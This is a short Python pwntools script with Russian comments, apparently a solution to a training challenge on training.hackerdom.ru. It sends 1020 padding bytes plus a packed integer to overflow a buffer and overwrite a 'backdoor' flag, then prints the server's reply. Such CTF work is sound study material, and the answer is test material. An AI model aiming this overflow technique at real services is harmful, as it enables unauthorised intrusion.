from pwn import *

# Подключаемся к серверу
conn = remote('training.hackerdom.ru', 60012)

# Создаем полезную нагрузку
payload = b'A' * 1020  # Заполняем буфер
payload += p32(1)  # Перезаписываем backdoor
# Отправляем полезную нагрузку
conn.send(payload)

# Получаем ответ от сервера
response = conn.recv()
print(response.decode(errors="ignore"))

# Закрываем соединение
conn.close()